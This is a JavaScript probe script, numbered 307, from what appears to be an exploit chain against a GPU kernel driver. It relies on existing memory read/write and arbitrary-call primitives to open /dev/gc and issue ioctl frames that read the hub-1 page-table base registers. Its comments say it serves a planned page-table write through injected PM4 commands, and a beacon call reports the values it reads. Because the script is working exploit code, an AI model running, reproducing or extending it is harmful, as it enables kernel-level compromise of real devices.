// probe307 — read-only: hub-1 per-vmid PT base registers, to find out which
// context the injected PM4 actually belongs to. The driver writes hub1 bases at
// 0x1a72b (vmid0 lo), 0x1a72c (hi), 0x1a72d (vmid1 lo), 0x1a72e (hi)
// (_gbase_set_context_base_addr_reg, 0x80bffb10). Hub0 gave:
//   vmid0 0x28eb=0x64de0005, vmid1 0x28ed=5, vmid2 0x28ef=0x64de8005.
// If 0x1a72d holds a real 0x..0005 value, our context is hub1-vmid1 and the PT
// write must target that register instead of 0x28ed.
// Pattern copied from probe293 (frame + read per round, close between).
globalThis.POC_ROUNDS = 7;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const SRC = [0x1a72b, 0x1a72c, 0x1a72d, 0x1a72e];
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v = [0, 0, 0, 0], fr = [-2, -2, -2, -2], cl = [-2, -2, -2];
function setframe(src) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  setframe(SRC[0]);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  const idx = (R - 1) / 2;
  if (R % 2 === 1) {
    setframe(SRC[idx]);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'frame' + idx },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' + idx },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' + idx }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const pv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = pv[1] === null ? -1 : Number(BigInt.asIntN(64, pv[1])); return false; }
  if (R % 2 === 1) {
    const idx = (R - 1) / 2;
    fr[idx] = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
    v[idx] = Number((u64(ro) >> 8n) & 0xffffffffn);
  } else {
    cl[(R - 2) / 2] = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
  }
  return R + 1 >= 7;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P307', `fd=${fd}|v0=${h(v[0])}/${h(v[1])}|v1=${h(v[2])}/${h(v[3])}|fr=${fr.join(',')}|cl=${cl.join(',')}`);
}
